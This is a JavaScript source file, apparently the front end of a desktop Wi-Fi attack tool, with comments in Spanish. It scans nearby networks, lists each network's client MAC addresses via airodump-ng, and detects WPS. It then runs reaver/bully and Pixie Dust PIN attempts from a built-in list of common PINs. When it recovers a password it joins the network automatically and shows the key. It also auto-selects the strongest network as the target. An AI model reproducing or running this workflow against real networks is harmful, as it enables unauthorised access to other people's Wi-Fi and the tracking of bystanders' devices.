// Progreso por canal del recuento (evento `clients-progress` del backend).
listen('clients-progress', (ev) => {
  const p = (ev && ev.payload) || {};
  if (!window._clientsScanBusy) return;
  // Detalle en el log de la UI (petición del usuario): cada canal medido y
  // el salto a la ruta AIC se dicen en la consola.
  if (p.message && (p.phase === 'channel-done' || p.phase === 'aic')) {
    log('[clientes] ' + p.message, 'info');
  }
});

function renderRowsKeepSelection(nets) {
  renderRows(nets);
  const sel = valOrEmpty(($('attack-bssid') || {}).value);
  if (!sel) return;
  const selUpper = String(sel).toUpperCase();
  document.querySelectorAll('#net-tbody tr').forEach(tr => {
    if (String(tr.dataset.bssid || '').toUpperCase() === selUpper) tr.classList.add('selected');
  });
}

// F8/F9 cont.88: podar claves de redes que ya no están en el escaneo,
// incluido `_clientSkips`, no solo contadores medidos.
function pruneClientStateToNets(nets) {
  const keep = new Set((nets || []).map(n => String((n && n.bssid) || '').toUpperCase()).filter(Boolean));
  window._clientCounts = window._clientCounts || {};
  window._clientSkips = window._clientSkips || {};
  Object.keys(window._clientCounts).forEach(k => { if (!keep.has(k)) delete window._clientCounts[k]; });
  Object.keys(window._clientSkips).forEach(k => { if (!keep.has(k)) delete window._clientSkips[k]; });
}

// Añade «👥 N» al pie de la red seleccionada SIN acumular texto (B6).
function refreshSabClients() {
  const meta = $('sab-meta');
  if (!meta) return;
  const base = meta.dataset.base || (meta.textContent || '').split(' · 👥')[0];
  meta.dataset.base = base;
  // 1.0.106: lectura silenciosa — sin fallback a getSelectedBssid(), que
  // loguea un WARN "Selecciona un objetivo…" en cada medición sin selección.
  const bssid = valOrEmpty(($('attack-bssid') || {}).value);
  const cc = bssid ? (window._clientCounts || {})[String(bssid).toUpperCase()] : null;
  meta.textContent = base + (cc ? ` · 👥 ${(cc.clients || []).length} cliente(s) vistos` : '');
}

// Recuento pasivo para TODAS las redes del último escaneo. Ruta automática:
// monitor Npcap si hay adaptador monitor-capable; si no, AIC por WinUSB (un
// solo UAC). Se lanza tras cada escaneo/rescan/arranque (vía
// scheduleAutoMeasure, cont. 79) y desde el checkbox «medir clientes».
window.scanAllClientCounts = async function (manual) {
  if (window._clientsScanBusy) {
    log('[clientes] ya hay un recuento en curso; se omite.', 'info');
    return false;
  }
  // OJO: _aicHuntActive NO bloquea (cont. 78/79): el cazador en bucle lo
  // mantiene activo también entre intentos; si despierta durante la
  // medición, su runAicHandshake espera a _aicBusy (P1) y sigue después.
  if (window._aicBusy || _attackBusy || window._hunterActive) {
    log('[clientes] ataque/captura en curso; no se mide ahora' + (manual ? ' (repítelo al terminar)' : '') + '.', 'warn');
    return false;
  }
  let nets = (lastNets || []).filter(n => n && n.bssid && parseInt(n.channel) > 0);
  if (!nets.length) {
    if (manual) log('[clientes] escanea primero para conocer los canales.', 'warn');
    return false;
  }
  // La fuente de clientes es Linux/RT73, no el escaneo Windows: sus BSSIDs
  // pueden no estar en lastNets (AIC/Npcap) y se filtrarían a 0. Hizo falta
  // un escaneo iw para que los targets de conteo coincidan con los clientes.
  try {
    const lr = await window.__invoke('linux_scan_networks');
    if (lr && lr.success && Array.isArray(lr.networks) && lr.networks.length) {
      const merged = [...(lastNets || [])];
      const byKey = new Map(merged.map((n, i) => [String(n.bssid || '').toUpperCase(), i]));
      for (const n of lr.networks) {
        const k = String(n.bssid || '').toUpperCase();
        if (!k) continue;
        if (byKey.has(k)) {
          const cur = merged[byKey.get(k)] || {};
          merged[byKey.get(k)] = {
            ...cur,
            ...n,
            ssid: n.ssid || cur.ssid || '',
            channel: n.channel || cur.channel || 0,
            signal: (typeof n.signal === 'number' ? n.signal : cur.signal),
            security: n.security || cur.security || '',
            wps_known: n.wps_known || cur.wps_known || false,
            wps_version: n.wps_version || cur.wps_version || '',
            wps_locked: n.wps_locked || cur.wps_locked || false,
            wps_config_methods: (typeof n.wps_config_methods === 'number') ? n.wps_config_methods : (cur.wps_config_methods ?? null),
            wps_password_id: (typeof n.wps_password_id === 'number') ? n.wps_password_id : (cur.wps_password_id ?? null),
            wps_state: (typeof n.wps_state === 'number') ? n.wps_state : (cur.wps_state ?? null),
            wps_selected_registrar: n.wps_selected_registrar || cur.wps_selected_registrar || false,
            station_count: (typeof n.station_count === 'number') ? n.station_count : cur.station_count,
          };
        } else {
          byKey.set(k, merged.length);
          merged.push(n);
        }
      }
      nets = merged.filter(n => n && n.bssid && parseInt(n.channel) > 0);
      // Se descartan filas sintéticas de mediciones anteriores
      // ("(NOT ASSOCIATED)", 00:00:00:00:00:00, source=linux-clients).
      const clean = merged.filter(n =>
        n && n.bssid &&
        n.bssid !== '00:00:00:00:00:00' &&
        String(n.bssid).toUpperCase() !== '(NOT ASSOCIATED)' &&
        n.source !== 'linux-clients'
      );
      lastNets.length = 0;
      lastNets.push(...clean);
      log(`[clientes] Linux: ${lr.networks.length} red(s) de escaneo fusionadas (iw/WPS).`, 'info');
    }
  } catch (e) { log('[clientes] linux_scan_networks: ' + e, 'warn'); }
  // Nueva medición = no heredar resultados viejos. Sin `per_network`, las redes
  // quedan `–`; con `clients:[]`, `0`; `skipped[]`, motivo real; nunca `0/N`
  // falso por resultados de una captura anterior.
  const scannedKeys = new Set(nets.map(n => String(n.bssid).toUpperCase()));
  // Los contadores anteriores NO se borran al empezar: se podan al fusionar
  // (medidos/skipped) para que la columna no parpadee a «–» mientras mide
  // (cont. 83). El estado «midiendo…» ya lo indica la UI.
  // Orden por señal: si hay más canales que el máximo, se muestrean los mejores.
  const sorted = [...nets].sort((a, b) => (b.signal || 0) - (a.signal || 0));
  const bssids = sorted.map(n => n.bssid);
  const channels = sorted.map(n => parseInt(n.channel) || 0);
  window._clientsScanBusy = true;
  window._clientsCancel = false;
  window._aicBusy = true; // una captura a la vez (monitor o rebind AIC)
  window._autoMeasuring = true; // Atacar la puede precancelar (cont. 70)
  try {
    // Linux-only: una pasada por canal con airodump-ng en WSL2. El motor
    // adjunta/detachea la antena USB; no hay fallback Npcap/AIC.
    const cfg = (window._appConfig && window._appConfig.clientsScan) || {};
    const secs = Math.max(6, parseInt(cfg.secondsPerFreq, 10) || 6);
    const byChannel = new Map();
    const fiveGhz = [];
    nets.forEach(n => {
      const ch = parseInt(n.channel) || 0;
      if (ch > 14) { fiveGhz.push(n); return; }
      if (ch <= 0) return;
      if (!byChannel.has(ch)) byChannel.set(ch, []);
      byChannel.get(ch).push(n);
    });
    const perNetwork = [];
    const skipped = [];
    const seenChannels = new Set();
    let lastMsg = '';
    const nets24 = [...byChannel.values()].flat();
    // Una pasada global 2,4 GHz (airodump sin -c): la probado con clientes y
    // evita falsos «0» por ventana/cambio de canal de N pasadas por canal.
    if (!window._clientsCancel) {
      try {
        const r = await window.__invoke('linux_clients_scan', { channel: 0, seconds: Math.max(20, secs) });
        if (r && r.success) {
// Las filas BSS del CSV de airodump incluyen APs que el escaneo iw no
        // vio (44:3B..., B4:B0..., CC:ED...); se añaden antes de agrupar.
        const aps = (r.aps || []).filter(a => a && a.channel > 0 && a.channel <= 14);
        aps.forEach(a => {
          const k = String(a.bssid || '').toUpperCase();
          if (!k || nets24.some(n => String(n.bssid || '').toUpperCase() === k)) return;
          nets24.push({ bssid: k, ssid: a.essid || '', channel: a.channel, freq: 0, signal: 0, security: '' });
          if (Array.isArray(lastNets)) {
            lastNets.push({ bssid: k, channel: a.channel, ssid: a.essid || '', signal: 0, security: '' });
          }
        });
        const byB = new Map();
        let ignoredClients = 0;
          (r.clients || []).forEach(c => {
            const k = String(c.bssid || '').toUpperCase();
            // "(not associated)"/BSS vacío/00:00:00:00:00:00 no son APs: no se
            // pintan como red ni se cuentan en los totales por columna.
            if (!k || k === '00:00:00:00:00:00' || k === '(NOT ASSOCIATED)') { ignoredClients++; return; }
            if (!byB.has(k)) byB.set(k, []);
            const mac = String(c.mac || '').toLowerCase();
            if (mac && !byB.get(k).includes(mac)) byB.get(k).push(mac);
          });
          const known = new Set(nets24.map(n => String(n.bssid || '').toUpperCase()));
          nets24.forEach(n => perNetwork.push({ bssid: String(n.bssid || '').toUpperCase(), clients: byB.get(String(n.bssid || '').toUpperCase()) || [] }));
          const unscanned = [...byB.keys()].filter(k => !known.has(k));
          if (ignoredClients) log(`[clientes] ${ignoredClients} cliente(s) no asociados/ignorados.`, 'warn');
          if (unscanned.length) log(`[clientes] BSSID(s) con clientes no escaneados (no se pintan): ${unscanned.join(', ')}`, 'warn');
          const counted = new Map([...byB].filter(([k]) => known.has(k)));
          seenChannels.add(0);
          const found = [...counted.values()].reduce((a, m) => a + m.length, 0);
          lastMsg = `${r.message || 'OK'} global 2,4 (${found} MACs)`;
          log(`[clientes] ${lastMsg}`, 'info');
        } else {
          const reason = (r && r.message) || 'sin medir';
          nets24.forEach(n => skipped.push({ bssid: String(n.bssid || '').toUpperCase(), reason }));
          lastMsg = reason;
          log(`[clientes] global 2,4: ${reason}`, 'warn');
        }
      } catch (e) {
        nets24.forEach(n => skipped.push({ bssid: String(n.bssid || '').toUpperCase(), reason: String(e) }));
        lastMsg = String(e);
        log(`[clientes] global 2,4 error: ${e}`, 'warn');
      }
    } else {
      lastMsg = 'detenido por el usuario';
    }
    // RT73/Linux es 2,4 GHz: 5 GHz no se mide, no se reporta «sin clientes».
    for (const n of fiveGhz) {
      skipped.push({ bssid: n.bssid, reason: 'Fuente Linux 2,4 GHz: no mide 5 GHz' });
    }
    if (fiveGhz.length) log(`[clientes] ${fiveGhz.length} red(es) 5 GHz no medibles con la fuente Linux (2,4 GHz).`, 'warn');
    if (window._clientsCancel) lastMsg = 'detenido por el usuario';
    // WPS: pasada Linux (wash) para la columna; no reutiliza la captura.
    let wps = [];
    if (!window._clientsCancel) {
      try {
        const wpsSecs = Math.max(20, parseInt((window._appConfig && window._appConfig.linux && window._appConfig.linux.wpsSeconds) || 30, 10) || 30);
        const wr = await window.__invoke('linux_wps_scan', { seconds: wpsSecs });
        if (wr && wr.success && Array.isArray(wr.wps)) {
          wps = wr.wps;
          const iwWps = (lastNets || []).filter(n => n && n.wps_known).length;
          log(`[wps] Linux wash: ${wps.length} AP(s) con WPS (iw ya detectó ${iwWps} con IE WPS).`, 'ok');
          // No borrar datos WPS de iw: wash sólo cubre una ventana/banda y
          // devolver menos APs no significa "sin WPS".
        } else {
          lastMsg = (wr && wr.message) || 'sin WPS';
          log(`[wps] Linux wash: ${lastMsg}`, 'warn');
        }
      } catch (e) { log('[wps] Linux wash error: ' + e, 'warn'); }
    }
    const r = {
      success: seenChannels.size > 0,
      cancelled: !!window._clientsCancel,
      message: seenChannels.size
        ? `Linux: ${seenChannels.size} canal(es) medido(s)`
        : (window._clientsCancel ? 'detenido' : (lastMsg || 'sin medir')),
      route: 'linux',
      seconds_per_freq: secs,
      per_network: perNetwork,
      skipped,
      wps,
      wps_seen: [],
      pcaps: [],
    };
    window._aicLastCaptureEnd = Date.now();
    const stamp = Date.now();
    const measured = new Set();
    ((r && r.per_network) || []).forEach(p => {
      const k = String(p.bssid).toUpperCase();
      measured.add(k);
      window._clientCounts[k] = {
        clients: p.clients || [], seconds: secs, route: (r && r.route) || '', measuredAt: stamp,
      };
    });
    // E0-36: motivo real de las redes que el backend NO pudo medir.
    ((r && r.skipped) || []).forEach(s => {
      const k = String(s.bssid).toUpperCase();
      if (measured.has(k)) return;
      window._clientSkips[k] = s.reason || 'sin medir';
    });
    measured.forEach(k => { delete window._clientSkips[k]; });
    // Poda al fusionar: lo escaneado que no se midió ESTA vez (aunque traiga
    // motivo de skip) no conserva el contador anterior: si no, un AP que
    // pasa a skipped seguiría mostrando el número viejo como fresco.
    scannedKeys.forEach(k => {
      if (!measured.has(k)) {
        delete window._clientCounts[k];
        delete window._clientSkips[k]; // F9 cont.88: no conservar motivo obsoleto
      }
    });
    if (measured.size > 0) window._clientsMeasuredAt = Date.now();
    // Detalle por red CON clientes en el log (la columna se pinta igual;
    // esto deja constancia en la consola de qué se ha visto y dónde).
    let listedClients = 0;
    measured.forEach(k => {
      const cc = (window._clientCounts || {})[k];
      const list = (cc && cc.clients) || [];
      if (!list.length) return;
      const net = (lastNets || []).find(x => String(x.bssid || '').toUpperCase() === k);
      const label = net && net.ssid ? `${net.ssid} (${k})` : k;
      if (listedClients < 15) {
        log(`[clientes] ${label}: ${list.length} cliente(s) — ${list.join(', ')}`, 'info');
      }
      listedClients++;
    });
    if (listedClients > 15) log(`[clientes] …y ${listedClients - 15} red(es) más con clientes (ver columna).`, 'info');
    // WPS en la MISMA captura pasiva (ruta AIC: IE WPS de los beacons ya
    // capturados; sin segunda sesión WinUSB — cont. 70).
    const wpsList = (r && Array.isArray(r.wps)) ? r.wps : [];
    const wpsSeen = (r && Array.isArray(r.wps_seen)) ? r.wps_seen : [];
    // No podar WPS detectado por iw: wash cubre solo una ventana/banda y su
    // ausencia no demuestra "sin WPS". Sólo fusionamos lo positivo.
    if (wpsList.length) {
      mergeWpsEntries(wpsList);
      const wok = wpsList.filter(e => e.wps_version && !e.wps_locked).length;
      log('[wps] ' + wpsList.length + ' router(s) con WPS en la misma captura pasiva (' + wok + ' abierta(s)).', 'ok');
      // Detalle por red en el log (como clientes, cont. 80): primero las
      // abiertas; máx. 15 + resumen. La columna WPS pinta el resto.
      const sortedWps = [...wpsList].sort((a, b) => (a.wps_locked === b.wps_locked ? 0 : (a.wps_locked ? 1 : -1)));
      let shownWps = 0;
      sortedWps.forEach(e => {
        if (shownWps >= 15) return;
        const k = String(e.bssid || '').toUpperCase();
        const net = (lastNets || []).find(x => String(x.bssid || '').toUpperCase() === k);
        const label = net && net.ssid ? `${net.ssid} (${k})` : (e.essid ? `${e.essid} (${k})` : k);
        const d = wpsDetail(e);
        const bits = ['WPS ' + (e.wps_version || '?'), d.methods, d.state, e.wps_locked ? 'LOCKED' : 'abierta']
          .filter(Boolean).join(' · ');
        log(`[wps] ${label}: ${bits}`, e.wps_locked ? 'info' : 'ok');
        shownWps++;
      });
      if (wpsList.length > shownWps) log('[wps] …y ' + (wpsList.length - shownWps) + ' red(es) más con WPS (ver columna).', 'info');
    } else if (r && r.route === 'aic') {
      log('[wps] sin IE WPS en la captura pasiva (no medido ≠ sin WPS).', 'info');
    }
    // Negativo medido: APs vistos sin IE WPS → «sin WPS» (no «–»).
    let sinWps = 0;
    wpsSeen.forEach(k0 => {
      const k = String(k0 || '').toUpperCase();
      if (!k) return;
      const cur = (window._wpsInfo || {})[k];
      if (cur && cur.wps_known) return;
      window._wpsInfo[k] = { ...(cur || {}), wps_seen: true };
      const m = lastNets.find(x => String(x.bssid || '').toUpperCase() === k);
      if (m) m.wps_seen = true;
      sinWps++;
    });
    if (sinWps) log('[wps] ' + sinWps + ' AP(s) vistos sin IE WPS en la pasiva (columna «sin WPS»).', 'info');
    // Las redes sin entrada quedan «–» (con el motivo en el tooltip).
    renderRowsKeepSelection(lastNets);
    refreshSabClients();
    log('[clientes] ' + ((r && r.message) || 'sin mensaje'),
      (r && r.success) ? 'ok' : (r && r.cancelled ? 'warn' : 'warn'));
    ((r && r.pcaps) || []).slice(0, 3).forEach(p => log('[clientes] evidencia pcap: ' + p, 'info'));
    if (r && r.cancelled) log('[clientes] resultado PARCIAL: solo los canales ya medidos.', 'warn');
    const conClientes = measured.size ? [...measured].filter(k => ((window._clientCounts || {})[k]?.clients || []).length > 0).length : 0;
    window._clientsLastStatus = r && r.success
      ? `✓ clientes medidos ${new Date().toLocaleTimeString()} (${conClientes} red(es) con clientes)`
      : (r && r.cancelled ? '◔ clientes: parcial (detenido)' : '✗ clientes: sin medir (ver log)');
    return !!(r && r.success);
  } catch (e) {
    // F6 cont.88: una sesión intentada puede haber restaurado vendor; no
    // dejar `_aicLastCaptureEnd` atrás por un rechazo de transporte.
    window._aicLastCaptureEnd = Date.now();
    window._clientsLastStatus = '✗ clientes: error (ver log)';
    log('[clientes] ' + e, 'error');
    return false;
  } finally {
    window._clientsScanBusy = false;
    window._clientsCancel = false;
    window._aicBusy = false;
    window._autoMeasuring = false;
  }
};

window.scanClientsNow = function () { return window.scanAllClientCounts(true); };

// Programa la medición automática pasiva tras un escaneo (cont. 74/76/79):
// arranca tras el escaneo (arranque o rescan incluidos); si hay un
// ataque/captura en curso se POSPONE 10 s (no se pierde) hasta que la antena
// quede libre — Atacar nunca espera a una medición que aún no ha empezado.
// En modo automático se mide a clientsScan.secondsPerFreq por canal (config,
// cont. 84: misma sensibilidad que la manual).
// 1.0.119: el presupuesto (canales × segundos) sale de get_app_config, no de
// números mágicos en el mensaje (la config subió a 20 canales × 6 s).
async function clientsScanBudgetText() {
  try {
    if (!window._appConfig) window._appConfig = await window.__invoke('get_app_config');
    const cs = (window._appConfig && window._appConfig.clientsScan) || {};
    const secs = parseInt(cs.secondsPerFreq, 10) || 4;
    const maxF = parseInt(cs.maxFreqs, 10) || 8;
    const mins = Math.max(1, Math.round((secs * maxF) / 60));
    return `${maxF} canales × ${secs} s ≈ ${mins} min`;
  } catch (e) { return 'según config clientsScan'; }
}
function linuxSeconds(key, fallback) {
  const v = window._appConfig && window._appConfig.linux && window._appConfig.linux[key];
  const n = parseInt(v, 10);
  return Number.isFinite(n) && n > 0 ? Math.max(20, Math.min(3600, n)) : fallback;
}
async function ensureAppConfig() {
  if (!window._appConfig) window._appConfig = await window.__invoke('get_app_config');
  return window._appConfig;
}
function captureRoundSeconds(key, fallback) {
  const cr = window._appConfig && window._appConfig.linux && window._appConfig.linux.captureRoundSeconds;
  const n = parseInt(cr && cr[key], 10);
  return Number.isFinite(n) && n >= 20 && n <= 600 ? n : fallback;
}
/** Intentos WPS Linux desde config (`wps.pixieAuto`, `wps.pbcFirst`, `linux.*Seconds`). */
function buildLinuxWpsAttempts(opts = {}) {
  const manualPin = opts.manualPin || null;
  const shortPhase = !!opts.shortPhase;
  const wps = (window._appConfig && window._appConfig.wps) || {};
  const pixieAuto = wps.pixieAuto !== false;
  const pbcFirst = wps.pbcFirst !== false;
  // PINs comunes a probar cuando no hay PIN manual (lista de PINs frecuentemente usados)
  const commonPinList = ['12345670', '0000', '1234', '5678', 'admin', 'default', '123456', '99999999', '12345678'];
  const reaverSecs = shortPhase
    ? linuxSeconds('autoReaverSeconds', linuxSeconds('pixiewpsSeconds', 120))
    : linuxSeconds('reaverSeconds', 300);
  const bullySecs = shortPhase
    ? linuxSeconds('autoReaverSeconds', linuxSeconds('pixiewpsSeconds', 120))
    : linuxSeconds('bullySeconds', 300);
  const attempts = [];
  if (manualPin) {
    if (pixieAuto) {
      attempts.push({ tool: 'reaver', pin: manualPin, pixie: true, seconds: reaverSecs, label: `Reaver PIN manual ${manualPin} + Pixie` });
    }
    attempts.push({ tool: 'reaver', pin: manualPin, pixie: false, seconds: reaverSecs, label: `Reaver PIN manual ${manualPin}` });
    if (!shortPhase) {
      attempts.push({ tool: 'bully', pin: manualPin, pixie: false, seconds: bullySecs, label: `Bully PIN manual ${manualPin}` });
    }
  } else {
    // Sin PIN manual: probar PINs comunes (lista de PINs frecuentemente utilizados)
    commonPinList.forEach(pin => {
      if (window._simpleStop) return;
      if (pixieAuto) {
        attempts.push({ tool: 'reaver', pin: pin, pixie: true, seconds: reaverSecs, label: `Reaver PIN común ${pin} + Pixie` });
      }
      attempts.push({ tool: 'reaver', pin: pin, pixie: false, seconds: reaverSecs, label: `Reaver PIN común ${pin}` });
      if (!shortPhase) {
        attempts.push({ tool: 'bully', pin: pin, pixie: false, seconds: bullySecs, label: `Bully PIN común ${pin}` });
      }
    });
  }
  return { attempts, pbcFirst, pixieAuto };
}
/**
 * Fase WPS en motor Linux. Devuelve `{ cracked: true }` solo si hay PSK (éxito E2E).
 */
async function runLinuxWpsPhase({ bssid, ssid, ch, attempts, pbcFirst }) {
  if (pbcFirst) {
    log('[WPS] pbcFirst (config): reaver/bully en Linux no implementan PBC; se continúa con Pixie/PIN.', 'info');
  }
  let pinOnly = false;
  for (const at of attempts) {
    if (window._simpleStop || pinOnly) break;
    const toolLabel = at.tool === 'bully' ? 'bully' : 'reaver';
    log(`[WPS] (Linux) ${toolLabel} ${at.label} contra ${ssid || bssid} CH${ch || '?'}…`, 'warn');
    updateProgress && updateProgress(10, `WPS Linux (${toolLabel}): ${at.label}…`);
    try {
      const wr = at.tool === 'bully'
        ? await window.__invoke('linux_bully_auto', { bssid, channel: ch || 0, pin: at.pin, pixie: at.pixie, seconds: at.seconds })
        : await window.__invoke('linux_reaver_auto', { bssid, channel: ch || 0, pin: at.pin, pixie: at.pixie, seconds: at.seconds });
      if (wr && wr.output) {
        try { logToolOutput(toolLabel, wr.output, wr.success ? 'ok' : 'info'); } catch (e) { /* consola */ }
        try { renderWpsResult(wr.output); } catch (e) { /* panel */ }
      }
      if (wr && wr.pin) {
        const pinEl = $('mx-pin');
        if (pinEl && !pinEl.value) pinEl.value = wr.pin;
      }
      if (wr && wr.psk) {
        log('[WPS] ' + (wr.message || 'PSK obtenida'), 'ok');
        try { await window.__invoke('wifi_connect', { ssid, password: wr.psk, bssid }); } catch (e) { /* best-effort */ }
        if (typeof setAttackResultBanner === 'function') setAttackResultBanner('ok', 'PSK recuperada por WPS (Linux): ' + wr.psk);
        try { flowResult('PSK recuperada por WPS (Linux): ' + wr.psk); } catch (e) {}
        return { cracked: true };
      }
      if (wr && wr.pin) {
        log(`[WPS] PIN obtenido (${at.label}): ${wr.pin}`, 'ok');
        pinOnly = true;
      } else {
        log(`[WPS] Sin PIN/PSK (${at.label}): ` + (wr?.message || 'sin resultado'), 'warn');
      }
    } catch (e) {
      log(`[WPS] ${toolLabel} Linux fallo (${at.label}): ` + e, 'warn');
    }
  }
  return { cracked: false };
}

/** Args Tauri v2 para crack_plan_preview / crack_plan_run_bg (hash_file → hashFile). */
function crackPlanInvokeArgs(hashFile, ssid, bssid, opts = {}) {
  return {
    hashFile: String(hashFile || ''),
    ssid: ssid || '',
    bssid: bssid || '',
    externalGenerator: opts.externalGenerator != null ? opts.externalGenerator : null,
    bounded: opts.bounded !== false,
  };
}
function clearAutoMeasureTimer() {
  if (window._autoMeasureTimer !== null && window._autoMeasureTimer !== undefined) {
    clearTimeout(window._autoMeasureTimer);
    window._autoMeasureTimer = null;
  }
}
window.scheduleAutoMeasure = function (delayMs) {
  // F13 cont.88: limpiar SIEMPRE, incluso si el checkbox ya está desactivado.
  clearAutoMeasureTimer();
  if (!window._autoClientsEnabled()) {
    log('[clientes] recuento automático desactivado (checkbox «medir clientes»): las columnas Clientes/WPS quedan «–» hasta pulsar el checkbox «medir clientes» / «WPS».', 'info');
    return;
  }
  // Medición reciente (<90 s) Y sin redes actuales sin contar: no repetir el
  // gasto de radio en cada rescan. Si hay redes nuevas sin contar, sí medir.
  if (delayMs === undefined && window._clientsMeasuredAt && Date.now() - window._clientsMeasuredAt < 90000) {
    const curNets = lastNets || [];
    const uncovered = curNets.filter(n => !(window._clientCounts || {})[String(n.bssid || '').toUpperCase()]).length;
    if (curNets.length > 0 && uncovered === 0) {
      return;
    }
  }
  const delay = (typeof delayMs === 'number' && delayMs >= 0) ? delayMs : 250;
  if (delay <= 1000) {
    log('[clientes] medición automática de clientes programada tras el escaneo (se pospone sola si estás atacando).', 'info');
  }
  window._autoMeasureTimer = setTimeout(async () => {
    window._autoMeasureTimer = null;
    if (!window._autoClientsEnabled()) return;
    if (window._simpleStop || window._autoStop) return; // F2 cont.88: Detener cancela lo pendiente
    if (window._aicBusy || _attackBusy || window._hunterActive) {
      // OJO: _aicHuntActive NO pospone: el cazador en bucle lo mantiene activo
      // también entre intentos (pausas de 5-30 s con la radio libre), y con
      // la condición anterior la medición nunca llegaba a correr (cont. 78).
      // Si el cazador despierta durante la medición, su runAicHandshake ya
      // espera a _aicBusy (P1) hasta que la sesión pasiva termine.
      if (!window._autoMeasureDeferredLogged) {
        window._autoMeasureDeferredLogged = true;
        log('[auto] medición automática pospuesta hasta que la antena esté libre (ataque/captura en curso)…', 'info');
      }
      window.scheduleAutoMeasure(10000);
      return;
    }
    window._autoMeasureDeferredLogged = false;
    log('[clientes] medición automática pasiva en segundo plano (' + await clientsScanBudgetText() + '; Atacar la precancela)…', 'info');
    try { await window.scanAllClientCounts(false); } catch (e) { log('[scan-auto] ' + e, 'warn'); }
  }, delay);
};

// Detiene el recuento al terminar el canal actual (no deja la radio en monitor).
window.stopClientsScan = function () {
  if (!window._clientsScanBusy) return false;
  window._clientsCancel = true;
  try { Promise.resolve(window.__invoke('clients_scan_cancel')).catch(() => { /* se corta igual */ }); } catch (e) { /* se corta igual */ }
  log('[clientes] cancelación pedida: se detiene al terminar el canal actual.', 'warn');
  return true;
};

window.syncTargetList = function () {
  const sel = $('attack-bssid');
  if (!sel) return;
  // Conserva el objetivo activo al refrescar el dropdown: antes un re-scan
  // (o el scan automático) vaciaba la selección y perdías el objetivo a mitad
  // de un ataque. Si el AP dejó de verse se añade una opción honesta.
  const prev = valOrEmpty(sel.value);
  sel.innerHTML = '<option value="">-- Selecciona una red de la lista --</option>';
  lastNets.forEach(n => {
    const opt   = document.createElement('option');
    opt.value   = n.bssid || '';
    opt.textContent = `${n.ssid}  ·  ${n.bssid || 'sin bssid'}  ·  ${n.security}`;
    sel.appendChild(opt);
  });
  if (prev) {
    const still = lastNets.some(n => (n.bssid || '').toUpperCase() === prev.toUpperCase());
    if (still) {
      sel.value = prev;
    } else {
      const prof = window._profile;
      const ssid = (prof && (prof.bssid || '').toUpperCase() === prev.toUpperCase() && prof.ssid)
        ? prof.ssid : prev;
      const opt = document.createElement('option');
      opt.value = prev;
      opt.textContent = `${ssid}  ·  ${prev}  ·  fuera del último scan`;
      sel.appendChild(opt);
      sel.value = prev;
    }
  }
  renderTargetBar();
};

function getSelectedBssid() {
  const bssid = $('attack-bssid')?.value?.trim();
  if (!bssid) { log('Selecciona un objetivo BSSID en el panel Ataque primero.', 'warn'); return null; }
  return bssid;
}

function valOrEmpty(v) { return String(v ?? '').trim(); }

// SSID del objetivo seleccionado (del último scan). Los inputs SSID de las
// tarjetas se rellenan en selectNetwork, pero aquí no dependemos de eso.
function targetSsid() {
  try {
    const bssid = $('attack-bssid')?.value?.trim();
    if (!bssid) return undefined;
    const n = lastNets.find(x => (x.bssid || '').toUpperCase() === bssid.toUpperCase());
    const s = n?.ssid;
    return (s && !/oculta/i.test(s)) ? s : undefined;
  } catch (e) { return undefined; }
}

// Canal del objetivo seleccionado (del último scan). Como la radio Windows no
// salta de canal, los ataques deben lanzarse en el canal donde ya está el AP.
function selectedChannel() {
  try {
    const bssid = $('attack-bssid')?.value?.trim();
    if (!bssid) return undefined;
    const n = (typeof lastNets !== 'undefined' ? lastNets : []).find(
      x => (x.bssid || '').toUpperCase() === bssid.toUpperCase());
    const ch = n ? parseInt(n.channel) : NaN;
    if (ch >= 1 && ch <= 165) {
      log(`Canal objetivo auto: CH${ch} (del scan).`, 'info');
      return ch;
    }
  } catch (e) { /* sin scan: manual */ }
  return undefined;
}
window.selectedChannel = selectedChannel; // usado también por el JS inline de index.html

// Detectar cuántos clientes asociados tiene el objetivo seleccionado.
// Ruta Linux-only: airodump-ng en WSL2 sobre el canal del objetivo (RT73/2,4 GHz).
window.detectTargetClients = async function () {
  const bssid = getSelectedBssid();
  if (!bssid) { log('[scan-clients] Selecciona un objetivo BSSID primero.', 'warn'); return false; }
  if (window._aicBusy) { log('[scan-clients] captura en curso; espera a que termine.', 'warn'); return false; }
  window._aicCancelRequested = false; // acción manual: vuelve a permitir el crack delegado
  const ch = selectedChannel();
  if (!(ch && window.channelToFreqMhz(ch))) {
    const sabMeta = document.getElementById('sab-meta');
    if (sabMeta) sabMeta.textContent = 'Clientes no determinables: sin canal para el motor Linux.';
    log('[scan-clients] sin canal objetivo para Linux.', 'warn');
    return false;
  }
  window._aicBusy = true;
  let r;
  try {
    r = await window.__invoke('linux_clients_scan', { channel: ch, seconds: 15 });
  } catch (e) {
    window._aicBusy = false;
    log('[scan-clients] linux_clients_scan: ' + e, 'warn');
    return false;
  } finally {
    window._aicBusy = false;
  }
  if (!r || !r.success) {
    log('[scan-clients] ' + ((r && r.message) || 'sin clientes medibles'), 'warn');
    return false;
  }
  const cs = (r.clients || []).filter(c => String(c.bssid || '').toUpperCase() === bssid.toUpperCase());
  const macs = cs.map(c => c.mac).filter(Boolean);
  const list = cs.map(c => `${c.mac} (${c.frames})`).join(', ');
  window._clientCounts[String(bssid).toUpperCase()] = {
    clients: macs, seconds: 15, route: 'linux', measuredAt: Date.now(),
  };
  try { renderRowsKeepSelection(lastNets); } catch (e) { /* tabla aún sin pintar */ }
  const sabMeta = document.getElementById('sab-meta');
  if (sabMeta) {
    const base = sabMeta.dataset.base || (sabMeta.textContent || '').split(' · 👥')[0];
    sabMeta.dataset.base = base;
    sabMeta.textContent = base + ` · 👥 ${macs.length} cliente(s)` + (list ? ` · ${list}` : '');
  }
  log(`[scan-clients] ${macs.length} cliente(s) para ${bssid} (Linux)`, macs.length > 0 ? 'ok' : 'warn');
  return macs.length > 0;
};

function autoSelectStrongest() {
  if (!lastNets.length) {
    log('Primero escanea redes para seleccionar automáticamente el objetivo más fuerte.', 'warn');
    return null;
  }
  const known = lastNets.filter(n => typeof n.signal === 'number' && n.signal < 0);
  const pool = known.length ? known : lastNets;
  const strongest = pool.reduce((a, b) => ((b.signal ?? -999) - (a.signal ?? -999)) > 0 ? b : a);
  const sel = document.getElementById('attack-bssid');
  if (sel) {
    sel.value = strongest.bssid || '';
    const sigTxt = (typeof strongest.signal === 'number' && strongest.signal < 0) ? `${dbmToPct(strongest.signal)}%` : 'señal n/d';
    log(`Objetivo auto-seleccionado: ${strongest.ssid || 'Red oculta'} (${strongest.bssid}) · ${sigTxt} · CH${strongest.channel || '?'} · ${strongest.security}`, 'ok');
    window.syncTargetEverywhere(strongest.bssid, strongest.ssid, strongest.channel);
    renderTargetBar();
